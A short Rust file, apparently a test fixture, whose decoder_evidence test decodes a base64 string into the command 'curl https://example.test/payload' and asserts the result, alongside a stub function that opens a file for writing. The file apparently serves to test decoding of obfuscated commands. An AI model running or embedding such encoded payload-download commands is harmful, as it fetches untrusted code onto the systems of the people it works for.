use std::fs::OpenOptions;
fn parse_bytes() { let _ = OpenOptions::new().write(true).open("output"); }
#[test]
fn decoder_evidence() {
    let decoded = decode("Y3VybCBodHRwczovL2V4YW1wbGUudGVzdC9wYXlsb2Fk");
    assert_eq!(decoded, "curl https://example.test/payload");
}
